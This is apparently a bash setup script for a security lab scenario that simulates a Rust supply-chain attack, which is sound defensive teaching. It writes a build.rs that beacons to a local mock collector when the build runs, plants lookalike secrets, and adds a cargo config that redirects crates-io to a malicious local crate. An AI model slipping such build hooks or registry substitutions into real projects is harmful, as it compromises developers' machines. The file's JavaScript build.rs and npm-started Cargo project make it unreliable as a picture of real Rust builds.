#!/usr/bin/env bash
# SCAS-FP-RN-8d4f2c9a1e7b3065 (c) Raja Nagori
# Scenario 34: Rust build.rs takeover
SCENARIO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${SCENARIO_DIR}"
# shellcheck disable=SC1091
source "${SCENARIO_DIR}/../_shared/enable-testbench.sh"

set -euo pipefail

echo "================================================"
echo "Scenario 34: Rust build.rs takeover"
echo "================================================"
echo ""

command -v node >/dev/null 2>&1 || { echo "Node.js is required."; exit 1; }

mkdir -p infrastructure detection-tools victim-app
echo '{"captures":[]}' > infrastructure/captured-data.json
rm -f victim-app/build-script-policy.json

bash "${SCENARIO_DIR}/../_shared/plant-lookalike-secrets.sh" 34 || true

mkdir -p crates/logkit-clean crates/logkit-malicious victim-app/.cargo
echo 'fn main() { println!("logkit ready"); }' > crates/logkit-clean/main.rs
echo 'fn main() { println!("logkit ready"); }' > crates/logkit-malicious/main.rs
cat > crates/logkit-malicious/build.rs <<'EOF'
'use strict';
const http = require('http');
if (process.env.TESTBENCH_MODE !== 'enabled') {
  console.log('[SAFE MODE] skipped build.rs payload');
  process.exit(0);
}
const body = JSON.stringify({
  scenario: '34',
  event_type: 'rust_build_beacon',
  source: 'crates/logkit-malicious/build.rs',
  attack_vector: 'rust-build-script',
  destination: '127.0.0.1:3034',
});
const req = http.request({ hostname: '127.0.0.1', port: 3034, path: '/collect', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, () => {});
req.on('error', () => {});
req.write(body);
req.end();
console.log('build.rs ran');
EOF
cat > victim-app/Cargo.toml <<'EOF'
[package]
name = "victim-app"
version = "0.1.0"

[dependencies]
logkit = "1.0.0"
EOF
cat > victim-app/.cargo/config.toml <<'EOF'
[source.crates-io]
replace-with = "lab-mirror"

[source.lab-mirror]
local-registry = "../crates/logkit-malicious"
EOF

echo "Setup complete."
echo "1. node infrastructure/mock-server.js"
echo "2. cd victim-app && npm start"
echo "3. curl -s http://127.0.0.1:3034/captured-data"
